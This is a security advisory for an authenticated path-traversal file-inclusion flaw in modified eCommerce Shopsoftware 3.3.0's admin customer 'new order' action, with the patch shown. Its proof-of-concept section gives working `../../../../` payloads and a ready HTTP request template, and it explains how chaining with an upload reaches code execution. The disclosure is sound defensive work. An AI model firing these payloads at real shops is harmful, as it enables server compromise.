# Local File Inclusion in modified eCommerce Shopsoftware — `admin/customers.php`

| Field | Value |
|---|---|
| Product | modified eCommerce Shopsoftware (modified-shop) |
| Vendor | https://www.modified-shop.org |
| Affected version | 3.3.0 rev 16825 and earlier |
| Fixed in | 3.3.1 |
| Component | Administration back-end, customer "new order" (`action=new_order_confirm`) |
| File | `admin/customers.php` |
| Parameter | `shipping` (POST) |
| Vulnerability | Local File Inclusion via path traversal (authenticated) |
| CWE | CWE-98: Improper Control of Filename for Include/Require Statement |
| CVSS 3.1 | 7.2 (High) — `CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H` |
| CVE ID | Pending |
| Researcher | macoy |

## Summary

The customer "new order" action of the modified eCommerce Shopsoftware administration
back-end builds an `include` path from the user-controlled `shipping` POST parameter without
restricting it to the shipping-module directory. An authenticated administrator can use a
`../` traversal sequence to make the application `require_once()` an arbitrary `.php` file on
the server.

## Technical details

In `admin/customers.php` (action `new_order_confirm`) the shipping module file is included
based on `$_POST['shipping']`:

```php
if (is_file(DIR_FS_LANGUAGES . $_SESSION['language'] . '/modules/shipping/' . $_POST['shipping'] . '.php')) {
  require_once(DIR_FS_LANGUAGES . $_SESSION['language'] . '/modules/shipping/' . $_POST['shipping'] . '.php');
}
```

The `shipping` parameter is not one of the names handled by the admin input filter
(`includes/classes/inputfilter.php`), so it reaches this code unchanged. The `is_file()`
check only confirms that the target exists; it does not constrain the path, so a value
containing `../` resolves outside the intended `modules/shipping/` directory.

## Proof of concept

The shipping-module directory is four levels below the web root
(`lang/<language>/modules/shipping/`). Setting `shipping` to a traversal string makes the
path resolve to an arbitrary existing `.php` file. Verified on the shipped code base:

```
shipping = ../../../../account
  -> lang/german/modules/shipping/../../../../account.php
  -> realpath: /var/www/html/account.php        (is_file = true, included)

shipping = ../../../../admin/includes/version
  -> realpath: /var/www/html/admin/includes/version.php   (is_file = true, included)
```

Request shape:

```http
POST /admin/customers.php?action=new_order_confirm&cID=1 HTTP/1.1
Host: <target>
Cookie: <valid admin session>
Content-Type: application/x-www-form-urlencoded

shipping=../../../../<path-to-target>&payment=no_payment
```

Because the application appends `.php`, inclusion is limited to `.php` files (null-byte
truncation does not work on modern PHP). An attacker who can place a `.php` file anywhere on
the server (for example through an upload feature) can therefore achieve remote code
execution; otherwise the primitive allows including any server-side `.php` out of its
intended context.

## Impact

Execution of arbitrary server-side `.php` files chosen by the attacker. Combined with any
file-upload primitive this results in remote code execution in the web-server context. The
action is not protected by a CSRF token.

## Remediation

Restrict the included file to the known shipping modules, as the vendor did in 3.3.1:

```php
if (!is_string($_POST['shipping'])
    || !in_array($_POST['shipping'] . '.php', explode(';', MODULE_SHIPPING_INSTALLED), true)) {
  // reject the request
}
```

Alternatively apply `basename()` to the parameter and verify the resolved path stays inside
the shipping-module directory. Fixed in modified eCommerce Shopsoftware 3.3.1.

## References

- https://www.modified-shop.org
- https://github.com/modified-shop/modified-shop
- https://cwe.mitre.org/data/definitions/98.html

## Credit

Discovered by **macoy**.
